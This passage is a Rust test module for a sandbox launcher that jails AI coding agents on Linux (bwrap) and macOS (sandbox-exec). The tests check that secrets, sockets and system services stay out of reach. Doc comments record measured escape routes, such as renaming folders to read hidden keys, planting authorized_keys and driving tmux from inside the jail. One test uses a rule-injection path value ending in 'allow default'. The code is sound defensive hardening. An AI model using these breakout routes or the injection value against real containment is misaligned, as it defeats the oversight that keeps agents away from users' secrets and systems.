        input.iw_config_link = true;
        input.iw_config_real = PathBuf::from("/srv/iw");
        let profile = build_macos_profile(&input).unwrap().profile;
        for path in [
            "/Volumes/keys/ssh",
            "/srv/iw",
            "/home/dev/.config/innerwarden",
        ] {
            for access in ["read", "write"] {
                let rule = format!("(deny file-{access}* (subpath \"{path}\"))");
                assert!(profile.contains(&rule), "{rule}");
            }
        }
    }

    /// M30-SEC-4: a profile's read-only path that holds where a dotdir the
    /// jail never shows leads (`extra_ro=/data`, `~/.ssh` a link to
    /// `/data/keys/ssh`) is refused, as one that holds `~/.ssh` itself is,
    /// naming the dotdir. A `deny_read` link into a read-only path that is
    /// there is covered there (the read-only paths are the person's own for
    /// a place that is there), as before the links were taken.
    ///
    /// FAILS ON REVERT: drop the hidden-target check for read-only paths and
    /// the jail shows the key through `/data`; drop `own_read_only` and
    /// `/data/app/.env` is left shown.
    #[test]
    fn a_read_only_path_over_where_a_dotdir_leads_is_refused_and_a_secret_there_is_covered() {
        let mut input = inputs(&["claude", "--print"]);
        input.args.extra_ro = vec![PathBuf::from("/data")];
        let (linux, _) = dotdir_plans(
            &[place("/home/dev/.ssh", Some("/data/keys/ssh"), true, true)],
            &input,
            Path::to_path_buf,
        );
        input.hidden_targets = linux.hidden;
        let refused = validate_jail_inputs(&input).unwrap_err().to_string();
        assert_eq!(
            refused,
            "unsafe extra read-only path '/data': it holds '/data/keys/ssh', where \
             /home/dev/.ssh leads, which the jail hides, and the jail shows nothing else of it"
        );
        let (masks, linked) = plan_denied_paths(
            &[steered(
                "/home/dev/proj/.env",
                "/data/app/.env",
                true,
                false,
            )],
            &facts_of(&input, false, Path::to_path_buf),
        );
        assert_eq!(masks, [mask("/data/app/.env", false)]);
        assert!(linked.left.is_empty(), "{:?}", linked.left);
    }

    /// M30-R3: a dotdir that a link leads into the project (GNU stow's
    /// `~/.ssh` a link to `dotfiles/ssh/.ssh`, the agent at work in
    /// `~/dotfiles`) is hidden there, and the launcher says so: the folder
    /// is empty in the jail, and nothing the agent writes there is kept.
    ///
    /// FAILS ON REVERT: drop the line from `plan_linked_places` and the
    /// project's folder is emptied without a word.
    #[test]
    fn a_dotdir_a_link_leads_into_the_project_is_hidden_there_and_said() {
        let mut input = inputs(&["claude", "--print"]);
        input.args.project = PathBuf::from("/home/dev/dotfiles");
        let led = "/home/dev/dotfiles/ssh/.ssh";
        let (linux, macos) = dotdir_plans(
            &[place("/home/dev/.ssh", Some(led), true, true)],
            &input,
            Path::to_path_buf,
        );
        let said = said_in_project(Path::new("/home/dev/.ssh"), Path::new(led));
        assert_eq!(linux.masks, [mask(led, true)]);
        assert_eq!(linux.left, std::slice::from_ref(&said));
        assert_eq!(macos.denies, paths(&[led]));
        assert_eq!(macos.left, [said]);
        // A `deny_read` path in the project is there by design: not said.
        let (_, linked) = plan_denied_paths(
            &[steered(
                "/home/dev/dotfiles/.env",
                "/home/dev/dotfiles/env/real",
                true,
                false,
            )],
            &facts_of(&input, false, Path::to_path_buf),
        );
        assert!(linked.left.is_empty(), "{:?}", linked.left);
    }

    /// M30C-2: a mount moves with the folder it is in, and Linux renames
    /// any folder that is not itself a mount point. A cover two or more
    /// folders below its bind (GNU stow's `~/.ssh` a link to
    /// `dotfiles/ssh/.ssh`, the agent at work in `~/dotfiles`; `~/.ssh` a
    /// link to `~/.config/keys/ssh`) was taken away by renaming the folder
    /// between, and a folder of the agent's took its name, which the host's
    /// link leads to. Each folder between is bound onto itself, right after
    /// the bind that holds it and before every mask; one right below its
    /// bind needs none, nor one a read-only path holds. macOS denies
    /// writing each folder above the place, as itself, that the jail may
    /// write: the project included. On Linux a common layout pins none, and
    /// the identified jail pins only its records' folders; macOS always
    /// closes the project and `~/.config`.
    ///
    /// FAILS ON REVERT: drop the pins from `build_linux_jail` or the
    /// literal denies from `build_macos_profile` and the folder between is
    /// neither a mount point nor closed.
    #[test]
    fn the_folders_above_a_cover_the_host_reaches_by_name_are_pinned() {
        let mut stow = inputs(&["claude", "--print"]);
        stow.args.project = PathBuf::from("/home/dev/dotfiles");
        stow.deny_paths.clear();
        let led = "/home/dev/dotfiles/ssh/.ssh";
        let (linux, macos) = dotdir_plans(
            &[place("/home/dev/.ssh", Some(led), true, true)],
            &stow,
            Path::to_path_buf,
        );
        stow.linked_masks = linux.masks;
        assert_eq!(
            linux_pins(&stow),
            [(PinRoot::Project, PathBuf::from("/home/dev/dotfiles/ssh"))]
        );
        let a = build_linux_jail(&stow).unwrap().bwrap_args;
        let project = a
            .windows(3)
            .position(|w| w[0] == "--bind" && w[1] == "/home/dev/dotfiles")
            .unwrap();
        let pin = a
            .windows(3)
            .position(|w| w[0] == "--bind" && w[1] == "/home/dev/dotfiles/ssh" && w[2] == w[1])
            .expect("the folder between is a mount point");
        let cover = a
            .windows(2)
            .position(|w| w[0] == "--tmpfs" && w[1] == led)
            .unwrap();
        assert!(project < pin && pin < cover, "{a:?}");
        stow.linked_denies = macos.denies;
        let profile = build_macos_profile(&stow).unwrap().profile;
        for folder in ["/home/dev/dotfiles/ssh", "/home/dev/dotfiles"] {
            let rule = macos_pin_rule(Path::new(folder));
            assert!(profile.contains(&rule), "{rule}");
        }
        assert!(!profile.contains(&macos_pin_rule(Path::new("/home/dev"))));
        // In a home folder the jail binds: pinned right after that bind.
        let mut keys = inputs(&["claude", "--print"]);
        keys.args.extra_ro = vec![PathBuf::from("/home/dev/.cache/ro")];
        let (linux, macos) = dotdir_plans(
            &[place(
                "/home/dev/.ssh",
                Some("/home/dev/.config/keys/ssh"),
                true,
                true,
            )],
            &keys,
            Path::to_path_buf,
        );
        keys.linked_masks = linux.masks;
        keys.hide_paths = vec![
            mask("/home/dev/.cache/ro/x/y", true),
            mask("/home/dev/.config/app", true),
        ];
        assert_eq!(
            linux_pins(&keys),
            [(PinRoot::Home, PathBuf::from("/home/dev/.config/keys"))]
        );
        let a = build_linux_jail(&keys).unwrap().bwrap_args;
        let pin = a
            .windows(3)
            .position(|w| w[0] == "--bind" && w[1] == "/home/dev/.config/keys")
            .unwrap();
        let last_dotdir = a
            .windows(2)
            .position(|w| w[0] == "--bind" && w[1] == "/home/dev/.cache")
            .unwrap();
        let iw = a
            .windows(2)
            .position(|w| w[1] == "/home/dev/.config/innerwarden")
            .unwrap();
        assert!(last_dotdir < pin && pin < iw, "{a:?}");
        keys.linked_denies = macos.denies;
        let profile = build_macos_profile(&keys).unwrap().profile;
        for folder in ["/home/dev/.config/keys", "/home/dev/.config"] {
            let rule = macos_pin_rule(Path::new(folder));
            assert!(profile.contains(&rule), "{rule}");
        }
        // A common layout: none on Linux; on macOS the project and
        // `~/.config` (`~/.claude` is never written, so never pinned).
        let plain = inputs(&["claude", "--print"]);
        assert!(linux_pins(&plain).is_empty());
        assert_eq!(
            macos_pins(&plain),
            [
                PathBuf::from("/home/dev/proj"),
                PathBuf::from("/home/dev/.config"),
            ]
        );
        assert_eq!(
            linux_pins(&identified_inputs()),
            [
                (PinRoot::Home, PathBuf::from("/home/dev/.local/state")),
                (
                    PinRoot::Home,
                    PathBuf::from("/home/dev/.local/state/innerwarden")
                ),
            ]
        );
    }

    /// JP-2 (JAIL-PINS fixes, `--deny-read`): on Linux the pins never took
    /// the `deny_read` covers as places, though macOS did. A `--deny-read`
    /// link (`proj/.env` a link to `~/.config/app/secrets.env`) is covered
    /// where it leads, in the `.config` bind, and `~/.config/app`, between
    /// that bind and the cover, could be renamed: the cover moved with it,
    /// and the jail put a file of its own at the name the host's link
    /// reads. A cover two folders inside the project had the same gap. Each
    /// folder the jail writes between the home and every cover is pinned
    /// now; a common layout still has none.
    ///
    /// FAILS ON REVERT: drop the `deny_paths` from the places of
    /// `linux_pins` and `~/.config/app` is neither pinned nor a mount point.
    #[test]
    fn the_folders_above_a_deny_read_cover_are_pinned_on_linux() {
        let mut input = inputs(&["claude", "--print"]);
        input.deny_paths = vec![
            mask("/home/dev/.config/app/secrets.env", false),
            mask("/home/dev/proj/a/b/.env", false),
            mask("/home/dev/proj/.env", false),
        ];
        assert_eq!(
            linux_pins(&input),
            [
                (PinRoot::Home, PathBuf::from("/home/dev/.config/app")),
                (PinRoot::Project, PathBuf::from("/home/dev/proj/a")),
                (PinRoot::Project, PathBuf::from("/home/dev/proj/a/b")),
            ]
        );
        let a = build_linux_jail(&input).unwrap().bwrap_args;
        let at = |w: &[&str]| {
            a.windows(w.len())
                .position(|x| x == w)
                .unwrap_or_else(|| panic!("{w:?} in {a:?}"))
        };
        let config = at(&["--bind", "/home/dev/.config", "/home/dev/.config"]);
        let app = at(&["--bind", "/home/dev/.config/app", "/home/dev/.config/app"]);
        let cover = at(&[
            "--ro-bind",
            "/dev/null",
            "/home/dev/.config/app/secrets.env",
        ]);
        let project = at(&["--bind", "/home/dev/proj", "/home/dev/proj"]);
        let inner = at(&["--bind", "/home/dev/proj/a/b", "/home/dev/proj/a/b"]);
        assert!(
            config < app && app < project && project < inner && inner < cover,
            "{a:?}"
        );
        // The common layout: covers right in the project, nothing pinned.
        assert!(linux_pins(&inputs(&["claude", "--print"])).is_empty());
        assert_eq!(
            build_linux_jail(&inputs(&["claude", "--print"]))
                .unwrap()
                .bwrap_args
                .join("\n"),
            GOLDEN_ARGV_PLAIN
        );
    }

    /// JAIL-PINS: a project two folders inside a home folder the jail binds
    /// (`~/.cache/work/proj`), and `~/.ssh` a link into it. The pins started
    /// at the nearest bind, the project's, so `~/.cache/work`, between the
    /// `~/.cache` bind and the project's, could be renamed (measured in a
    /// plain and an identified jail): the project's mount and the cover in
    /// it moved with it, the folder the jail made at the old name was where
    /// the host's `~/.ssh` led, and a planted `authorized_keys` reached it.
    /// Every folder the jail writes between the home and the place is pinned
    /// now, right after the bind that shows it: `~/.cache/work` after the
    /// home folders and before the project, `keys` after the project. A
    /// folder a read-only bind shows is never pinned; the folder above that
    /// bind still is. macOS closes the same folders, and the project.
    ///
    /// FAILS ON REVERT: pin only below the nearest bind and `~/.cache/work`
    /// is neither pinned nor a mount point.
    #[test]
    fn every_folder_the_jail_writes_between_the_home_and_a_cover_is_pinned() {
        let mut nested = inputs(&["claude", "--print"]);
        nested.args.project = PathBuf::from("/home/dev/.cache/work/proj");
        nested.deny_paths.clear();
        let led = "/home/dev/.cache/work/proj/keys/ssh";
        let (linux, macos) = dotdir_plans(
            &[place("/home/dev/.ssh", Some(led), true, true)],
            &nested,
            Path::to_path_buf,
        );
        nested.linked_masks = linux.masks;
        nested.linked_denies = macos.denies;
        assert_eq!(
            linux_pins(&nested),
            [
                (PinRoot::Home, PathBuf::from("/home/dev/.cache/work")),
                (
                    PinRoot::Project,
                    PathBuf::from("/home/dev/.cache/work/proj/keys")
                ),
            ]
        );
        let a = build_linux_jail(&nested).unwrap().bwrap_args;
        let at = |w: &[&str]| {
            a.windows(w.len())
                .position(|x| x == w)
                .unwrap_or_else(|| panic!("{w:?} in {a:?}"))
        };
        let cache = at(&["--bind", "/home/dev/.cache", "/home/dev/.cache"]);
        let work = at(&["--bind", "/home/dev/.cache/work", "/home/dev/.cache/work"]);
        let project = at(&[
            "--bind",
            "/home/dev/.cache/work/proj",
            "/home/dev/.cache/work/proj",
        ]);
        let keys = at(&[
            "--bind",
            "/home/dev/.cache/work/proj/keys",
            "/home/dev/.cache/work/proj/keys",
        ]);
        let cover = at(&["--tmpfs", led]);
        assert!(
            cache < work && work < project && project < keys && keys < cover,
            "{a:?}"
        );
        // A read-only bind in between: nothing in it is pinned, and the
        // folder above it still is.
        let mut read_only = inputs(&["claude", "--print"]);
        read_only.args.extra_ro = vec![PathBuf::from("/home/dev/.cache/work/ro")];
        read_only.hide_paths = vec![mask("/home/dev/.cache/work/ro/x/y", true)];
        assert_eq!(
            linux_pins(&read_only),
            [(PinRoot::Home, PathBuf::from("/home/dev/.cache/work"))]
        );
        // A place the jail shows only in its own empty home is nobody's to
        // rename: nothing.
        let mut own = inputs(&["claude", "--print"]);
        own.hide_paths = vec![mask("/home/dev/notes/a/b", true)];
        assert!(linux_pins(&own).is_empty());
        let profile = build_macos_profile(&nested).unwrap().profile;
        for folder in [
            "/home/dev/.cache",
            "/home/dev/.cache/work",
            "/home/dev/.cache/work/proj",
            "/home/dev/.cache/work/proj/keys",
        ] {
            let rule = macos_pin_rule(Path::new(folder));
            assert!(profile.contains(&rule), "{rule}");
        }
    }

    /// JP-1 (JAIL-PINS fixes): the pins walk a place by its spelling, so a
    /// place spelled through `..` (the records folder of an
    /// `XDG_STATE_HOME=~/.local/state/../../.cache/st`) gave the pin
    /// `~/.local/state/../..`, which bwrap took for the host's home and
    /// bound read-write over the jail's empty one. Such a place is never
    /// walked, and the home, or a folder above it, is never pinned; the
    /// records folder itself is never spelled so
    /// ([`a_state_home_with_a_parent_step_is_ignored`]).
    ///
    /// FAILS ON REVERT: walk every place as spelled and the home is pinned
    /// as `/home/dev/.local/state/../..`.
    #[test]
    fn a_place_spelled_through_a_parent_step_never_pins_the_home() {
        let mut input = identified_inputs();
        input.records_dirs = vec![PathBuf::from(
            "/home/dev/.local/state/../../.cache/st/innerwarden/instances",
        )];
        let plain = |path: &Path| {
            path.components().all(|step| {
                matches!(
                    step,
                    std::path::Component::RootDir | std::path::Component::Normal(_)
                )
            })
        };
        let pins = linux_pins(&input);
        assert!(
            pins.iter()
                .all(|(_, folder)| plain(folder) && !input.home.starts_with(folder)),
            "{pins:?}"
        );
        // No bind in the whole jail is spelled through `..` or is the home.
        let a = build_linux_jail(&input).unwrap().bwrap_args;
        for bind in a.windows(3).filter(|w| w[0] == "--bind") {
            let at = Path::new(&bind[1]);
            assert!(plain(at) && at != input.home, "{bind:?} in {a:?}");
        }
        // Not even under a bind that holds the home (a project above it,
        // which the jail refuses anyway): the walk stops at the home.
        let mut above = inputs(&["claude", "--print"]);
        above.args.project = PathBuf::from("/home");
        above.deny_paths.clear();
        above.hide_paths = vec![mask("/home/dev/notes/a", true)];
        let pins = linux_pins(&above);
        assert!(
            pins.contains(&(PinRoot::Project, PathBuf::from("/home/dev/notes")))
                && pins
                    .iter()
                    .all(|(_, folder)| !above.home.starts_with(folder)),
            "{pins:?}"
        );
        // A plain place keeps its pins.
        assert_eq!(
            linux_pins(&identified_inputs()),
            [
                (PinRoot::Home, PathBuf::from("/home/dev/.local/state")),
                (
                    PinRoot::Home,
                    PathBuf::from("/home/dev/.local/state/innerwarden")
                ),
            ]
        );
    }

    /// JAIL-PINS: an identified Linux jail with the launcher's records behind
    /// a link in a folder the jail writes cannot be protected (a mount pins a
    /// folder, never a link), so it is refused, and the words say why and
    /// give the one remedy that works there. The remedy of the other places
    /// ("link it straight to its place") would put a link to the records in
    /// that same folder, refused again. Names are printed escaped.
    ///
    /// FAILS ON REVERT: refuse with `steered_link_refused` and the remedy
    /// cannot be followed.
    #[test]
    fn the_records_behind_a_link_are_refused_with_the_one_remedy_that_works() {
        let said = records_link_refused(
            Path::new("/home/dev/.local/state/innerwarden/instances"),
            Path::new("/home/dev/.local/state"),
        )
        .to_string();
        assert!(
            said.starts_with(
                "the launcher keeps its records of identified jails in \
                 /home/dev/.local/state/innerwarden/instances, and the way there goes through \
                 /home/dev/.local/state, a link in a folder a program in the jail can write"
            ),
            "{said}"
        );
        assert!(
            said.contains("the identified jail does not start"),
            "{said}"
        );
        assert!(
            said.ends_with(
                "Replace /home/dev/.local/state with the folder it leads to, and start the jail again"
            ),
            "{said}"
        );
        assert!(!said.contains("straight to its place"), "{said}");
        let odd = records_link_refused(Path::new("/home/dev/a\nb"), Path::new("/home/dev/a\nb"))
            .to_string();
        assert!(!odd.contains('\n'), "{odd}");
    }

    /// macOS: the profile let a program in the jail look up every mach
    /// service the account reaches, so it wrote the person's pasteboard
    /// (measured with sandbox-exec on macOS 26.6), and LaunchServices,
    /// Apple Events and launchd stayed closed only because nothing allowed
    /// them yet. Every macOS profile now looks up each service by name, from
    /// the measured list alone (trust only with the network), registers
    /// none, and ends with the denies of opening through LaunchServices, of
    /// Apple Events, of a launchd job and of the two services behind them,
    /// after every allow.
    ///
    /// FAILS ON REVERT: put back the bare `(allow mach-lookup)` or
    /// `(allow mach-register)`, or drop the last denies.
    #[test]
    fn a_macos_jail_looks_up_named_services_only_and_denies_the_ways_out_last() {
        let mut rich = inputs(&["claude", "--print"]);
        rich.deny_paths.push(mask("/home/dev/proj/sub/.env", false));
        rich.worktree = Some(Worktree {
            git_dir: PathBuf::from("/home/dev/repo/.git/worktrees/w"),
            common_dir: PathBuf::from("/home/dev/repo/.git"),
        });
        let mut offline = inputs(&["claude", "--print"]);
        offline.args.allow_net = false;
        let named = |list: &[(&str, &str)]| -> Vec<String> {
            list.iter()
                .map(|(name, _)| format!("(allow mach-lookup (global-name \"{name}\"))"))
                .collect()
        };
        for (input, net) in [
            (inputs(&["claude", "--print"]), true),
            (rich, true),
            (offline, false),
        ] {
            let profile = build_macos_profile(&input).unwrap().profile;
            let lines: Vec<&str> = profile.lines().collect();
            for bare in [
                "(allow mach-lookup)",
                "(allow mach-register)",
                "(allow default)",
            ] {
                assert!(!lines.contains(&bare), "{bare}: {profile}");
            }
            assert!(
                !lines
                    .iter()
                    .any(|l| l.starts_with("(allow") && l.contains("mach-register")),
                "{profile}"
            );
            let mut allowed = named(MACOS_MACH_SERVICES);
            if net {
                allowed.extend(named(MACOS_NET_MACH_SERVICES));
            }
            let lookups: Vec<String> = lines
                .iter()
                .filter(|l| l.starts_with("(allow") && l.contains("mach-lookup"))
                .map(|l| l.to_string())
                .collect();
            assert_eq!(lookups, allowed, "{profile}");
            assert_eq!(
                profile.contains("com.apple.trustd.agent"),
                net,
                "trust is looked up only with the network: {profile}"
            );
            for out in [
                "launchservices",
                "appleevents",
                "pasteboard",
                "coreservices",
                "xpc.launchd",
            ] {
                assert!(
                    !lookups.iter().any(|l| l.contains(out)),
                    "{out} looked up: {profile}"
                );
            }
            assert!(profile.ends_with(MACOS_ESCAPE_DENIES), "{profile}");
            for deny in [
                "(deny lsopen)",
                "(deny appleevent-send)",
                "(deny job-creation)",
                "(deny mach-lookup (global-name \"com.apple.coreservices.launchservicesd\"))",
                "(deny mach-lookup (global-name \"com.apple.coreservices.appleevents\"))",
                "(deny file-ioctl (ioctl-command #x80017472))",
            ] {
                let at = lines.iter().position(|l| *l == deny).expect(deny);
                assert!(
                    !lines[at..].iter().any(|l| l.starts_with("(allow")),
                    "an allow after {deny}: {profile}"
                );
            }
        }
        for (name, why) in MACOS_MACH_SERVICES.iter().chain(MACOS_NET_MACH_SERVICES) {
            assert!(name.starts_with("com.apple."), "{name}");
            assert!(why.contains("without it"), "{name}: {why}");
        }
    }

    /// macOS: with the sockets in the temporary folders closed (they are the
    /// account's tmux's and ssh-agent's), a program that makes its own
    /// socket in `TMPDIR` lost it: Python's `multiprocessing.Manager` failed
    /// with "Operation not permitted" (measured with sandbox-exec on macOS
    /// 26.6). A jail with a temporary folder of its own now gets it under
    /// `TMPDIR`, `TMP` and `TEMP`, may read, write and connect in it, and
    /// cannot move it; every other jail's (`iwj.` in `/private/tmp`) is
    /// closed to it, before its own is given back. Without one, the others
    /// are closed all the same and the environment is as it was.
    ///
    /// FAILS ON REVERT: drop [`macos_own_tmp_rules`] from the profile, the
    /// folder from [`macos_socket_rules`] or the names from
    /// [`compute_jail_env`].
    #[test]
    fn a_macos_jail_gets_a_temporary_folder_of_its_own_and_no_other_jails() {
        let own = "/private/tmp/iwj.Ab3dEf9h";
        let mut input = inputs(&["claude", "--print"]);
        input.own_tmp = Some(PathBuf::from(own));
        let plan = build_macos_profile(&input).unwrap();
        for name in OWN_TMP_ENV {
            assert!(
                plan.env.iter().any(|(n, v)| n == name && v == own),
                "{name}: {:?}",
                plan.env
            );
        }
        let lines: Vec<&str> = plan.profile.lines().collect();
        let at = |line: &str| {
            lines
                .iter()
                .position(|l| *l == line)
                .unwrap_or_else(|| panic!("{line}: {}", plan.profile))
        };
        let others = at(r#"(deny file-read* file-write* (regex #"^/private/tmp/iwj\."))"#);
        let given = at(&format!(
            "(allow file-read* file-write* (subpath \"{own}\"))"
        ));
        let kept = at(&format!(
            "(deny file-write-unlink file-write-create (literal \"{own}\"))"
        ));
        let no_socket = at("(deny network-outbound (remote unix-socket))");
        let its_sockets = at(&format!(
            "(allow network-outbound (remote unix-socket (subpath \"{own}\")))"
        ));
        assert!(others < given && given < kept, "{}", plan.profile);
        assert!(no_socket < its_sockets, "{}", plan.profile);
        assert!(plan.profile.ends_with(MACOS_ESCAPE_DENIES));
        // A socket in it fits the 104 bytes macOS allows, with the two names
        // Python's multiprocessing puts under it.
        assert!(format!("{own}/pymp-abcdefgh/listener-abcdefgh").len() < 104);
        assert!(own.starts_with(&format!("{MACOS_OWN_TMP_BASE}/{MACOS_OWN_TMP_PREFIX}")));
        // Without one: the others closed, nothing given, the names as they were.
        let bare = build_macos_profile(&inputs(&["claude", "--print"])).unwrap();
        assert!(bare
            .profile
            .contains(r#"(deny file-read* file-write* (regex #"^/private/tmp/iwj\."))"#));
        assert!(!bare.profile.contains("/private/tmp/iwj.A"));
        assert!(!bare
            .env
            .iter()
            .any(|(n, _)| OWN_TMP_ENV.contains(&n.as_str())));
        // Linux plans no such folder and hands in no such name.
        assert!(!build_linux_jail(&inputs(&["claude"]))
            .unwrap()
            .env
            .iter()
            .any(|(n, _)| OWN_TMP_ENV.contains(&n.as_str())));
    }

    /// macOS: `(allow network*)` let a program in the jail connect to every
    /// unix socket of the account. Measured with sandbox-exec on macOS 26.6:
    /// a tmux server of the account ran `tmux new-window` from the jail, a
    /// command outside it, and its ssh-agent, gpg-agent and docker answered.
    /// Every profile with the network now refuses each unix socket but those
    /// in the project and a worktree's git folders, the system's resolver
    /// and each one let in by name, where it leads and as named; never in
    /// the temporary folders or the home's folders the jail also writes,
    /// which the account's own daemons use. Offline, no rule: the sandbox
    /// refuses every socket by default.
    ///
    /// FAILS ON REVERT: drop [`macos_socket_rules`] from the profile.
    #[test]
    fn a_macos_jail_connects_only_to_its_own_sockets_the_resolver_and_those_let_in() {
        let mut rich = inputs(&["claude", "--print"]);
        rich.worktree = Some(Worktree {
            git_dir: PathBuf::from("/home/dev/repo/.git/worktrees/w"),
            common_dir: PathBuf::from("/home/dev/repo/.git"),
        });
        rich.args.allow_sockets = vec![AllowedSocket {
            named: PathBuf::from("/var/run/docker.sock"),
            real: PathBuf::from("/home/dev/.docker/run/docker.sock"),
        }];
        let profile = build_macos_profile(&rich).unwrap().profile;
        let lines: Vec<&str> = profile.lines().collect();
        let deny = lines
            .iter()
            .position(|l| *l == "(deny network-outbound (remote unix-socket))")
            .expect("every unix socket refused");
        let network = lines.iter().position(|l| *l == "(allow network*)").unwrap();
        assert!(network < deny, "{profile}");
        let sockets: Vec<(usize, &str)> = lines
            .iter()
            .enumerate()
            .filter(|(_, l)| l.contains("unix-socket") && l.starts_with("(allow"))
            .map(|(at, l)| (at, *l))
            .collect();
        let rule = |filter: &str, path: &str| {
            format!("(allow network-outbound (remote unix-socket ({filter} \"{path}\")))")
        };
        assert_eq!(
            sockets
                .iter()
                .map(|(_, l)| l.to_string())
                .collect::<Vec<_>>(),
            [
                rule("subpath", "/home/dev/proj"),
                rule("subpath", "/home/dev/repo/.git/worktrees/w"),
                rule("subpath", "/home/dev/repo/.git"),
                rule("path-literal", "/private/var/run/mDNSResponder"),
                rule("path-literal", "/home/dev/.docker/run/docker.sock"),
                rule("path-literal", "/var/run/docker.sock"),
            ],
            "{profile}"
        );
        assert!(sockets.iter().all(|(at, _)| *at > deny), "{profile}");
        for shared in [
            "/tmp",
            "/private/tmp",
            "/private/var/tmp",
            "/private/var/folders",
            "/home/dev/.cache",
            "/home/dev/.local",
            "/home/dev/.config",
            "/home/dev/Library/Caches",
        ] {
            assert!(
                !sockets
                    .iter()
                    .any(|(_, l)| l.contains(&format!("\"{shared}\""))),
                "{shared}: {profile}"
            );
        }
        assert!(profile.ends_with(MACOS_ESCAPE_DENIES), "{profile}");
        // Without the network, no socket rule: `(deny default)` refuses them.
        let mut offline = inputs(&["claude", "--print"]);
        offline.args.allow_net = false;
        let quiet = build_macos_profile(&offline).unwrap().profile;
        assert!(!quiet.contains("unix-socket"), "{quiet}");
        // A path that would break out of the rule stays in its string.
        let mut odd = inputs(&["claude", "--print"]);
        odd.args.allow_sockets = vec![AllowedSocket {
            named: PathBuf::from("/tmp/a\")) (allow default"),
            real: PathBuf::from("/tmp/a\")) (allow default"),
        }];
        let odd = build_macos_profile(&odd).unwrap().profile;
        assert!(
            odd.contains(r#"(path-literal "/tmp/a\")) (allow default")))"#),
            "{odd}"
        );
        assert!(!odd.lines().any(|l| l == "(allow default)"), "{odd}");
        for (path, why) in MACOS_SYSTEM_SOCKETS {
            assert!(path.starts_with("/private/var/run/"), "{path}");
            assert!(why.contains("without it"), "{path}: {why}");
        }
    }

    /// Linux: the jail shows none of the host's `/tmp`, `/run` and `/var`, so
    /// the account's tmux, ssh-agent, gpg-agent, session bus and docker are
    /// out of its reach (measured on Linux 7.0), and a person who needs one
    /// had no way to let it in. `--allow-socket` binds that socket,
    /// read-only, at the place they named, after the `/run` and `/tmp` of
    /// the jail's own and before `~/.config` turns read-only; nothing else
    /// of the jail changes.
    ///
    /// FAILS ON REVERT: drop the binds of `allow_sockets` from
    /// [`build_linux_jail`].
    #[test]
    fn a_linux_jail_binds_a_socket_let_in_read_only_where_it_was_named() {
        let mut input = inputs(&["claude"]);
        let before = build_linux_jail(&input).unwrap().bwrap_args;
        input.args.allow_sockets = vec![AllowedSocket {
            named: PathBuf::from("/var/run/docker.sock"),
            real: PathBuf::from("/run/docker.sock"),
        }];
        let a = build_linux_jail(&input).unwrap().bwrap_args;
        let at = a
            .windows(3)
            .position(|w| w == ["--ro-bind", "/run/docker.sock", "/var/run/docker.sock"])
            .unwrap_or_else(|| panic!("{a:?}"));
        for own in ["/run", "/tmp"] {
            let tmpfs = a
                .windows(2)
                .position(|w| w == ["--tmpfs", own])
                .unwrap_or_else(|| panic!("{own}: {a:?}"));
            assert!(tmpfs < at, "{own}: {a:?}");
        }
        if let Some(read_only) = a
            .windows(2)
            .position(|w| w == ["--remount-ro", "/home/dev/.config"])
        {
            assert!(at < read_only, "{a:?}");
        }
        assert_eq!(a.len(), before.len() + 3, "{a:?}");
        assert!(!before.iter().any(|w| w.contains("docker.sock")));
    }

    /// `--allow-socket` takes one absolute path each time; a relative path,
    /// a missing one and an abstract socket (`@name`) are refused before any
    /// jail is built.
    #[test]
    fn allow_socket_takes_an_absolute_path_and_never_an_abstract_socket() {
        let parse = |argv: &[&str]| {
            parse_contain_args(&argv.iter().map(|s| s.to_string()).collect::<Vec<_>>())
        };
        let a = parse(&[
            "--allow-socket",
            "/var/run/docker.sock",
            "--allow-socket",
            "/tmp/s",
            "--",
            "x",
        ])
        .unwrap();
        assert_eq!(
            a.allow_sockets
                .iter()
                .map(|s| s.named.clone())
                .collect::<Vec<_>>(),
            paths(&["/var/run/docker.sock", "/tmp/s"])
        );
        assert!(a.allow_sockets.iter().all(|s| s.named == s.real));
        assert!(parse(&["--", "x"]).unwrap().allow_sockets.is_empty());
        for bad in [
            &["--allow-socket", "docker.sock", "--", "x"][..],
            &["--allow-socket", "@/tmp/.X11-unix/X0", "--", "x"],
            &["--allow-socket"],
        ] {
            assert!(
                matches!(parse(bad), Err(ContainError::Unsupported(_))),
                "{bad:?}"
            );
        }
    }

    /// JAIL-PINS (macOS): the sandbox denies by path, and lets a program in
    /// the jail rename a folder it may write; what was denied under it is
    /// not denied at the new name. Measured on macOS with every default
    /// profile: `mv ~/.config` read InnerWarden's model key, `mv` of the
    /// project read its `.env`, `mv` of a folder between the project and a
    /// `deny_read` path read that secret, and a link of the jail's own put at
    /// `~/.config` had the host's guard read the `suppress.toml` planted
    /// there. Every macOS profile now closes, each as itself, the project,
    /// `~/.config`, every folder between the project and each denied path,
    /// and every folder above where InnerWarden's folder leads that the jail
    /// may write. Never the home, never what is in them.
    ///
    /// FAILS ON REVERT: pin only the folders above a linked place (the pins
    /// of #211) and none of these is closed; drop the project and it moves.
    #[test]
    fn a_macos_jail_never_moves_a_folder_above_what_it_denies() {
        let mut input = inputs(&["claude", "--print"]);
        input
            .deny_paths
            .push(mask("/home/dev/proj/sub/dir/.env", false));
        input
            .deny_paths
            .push(mask("/home/dev/.cache/tool/token", false));
        assert_eq!(
            macos_pins(&input),
            // Not `~/.claude`: the jail writes nothing in it, so nothing
            // there is renamed.
            paths(&[
                "/home/dev/proj",
                "/home/dev/.config",
                "/home/dev/.cache",
                "/home/dev/proj/sub",
                "/home/dev/.cache/tool",
                "/home/dev/proj/sub/dir",
            ])
        );
        let profile = build_macos_profile(&input).unwrap().profile;
        let last_deny = profile
            .rfind("(deny file-write* (subpath")
            .expect("the write denies");
        for folder in macos_pins(&input) {
            let rule = macos_pin_rule(&folder);
            let at = profile.find(&rule).unwrap_or_else(|| panic!("{rule}"));
            assert!(at > last_deny, "{rule} before a deny it guards");
        }
        assert!(!profile.contains(&macos_pin_rule(Path::new("/home/dev"))));
        // Only renaming, removal and replacement: a rule on all of writing
        // also made the folder read as not writable (`access(W_OK)`) and
        // refused its mode and times, which `create-next-app`, `rsync -a`
        // and `cp -a` into the project need.
        assert!(
            !profile.contains("(deny file-write* (literal"),
            "a pin denies all of writing: {profile}"
        );
        // A project with nothing denied in it is closed too: the sandbox
        // must never let it move from under the name the jail works at.
        let mut bare = inputs(&["claude", "--print"]);
        bare.deny_paths.clear();
        assert_eq!(
            macos_pins(&bare),
            paths(&["/home/dev/proj", "/home/dev/.config"])
        );
        // Where `~/.config` is a link into a folder the jail writes: the
        // folders above where it leads are closed too.
        let mut linked = inputs(&["claude", "--print"]);
        linked.iw_config_real = PathBuf::from("/home/dev/.local/cfg/innerwarden");
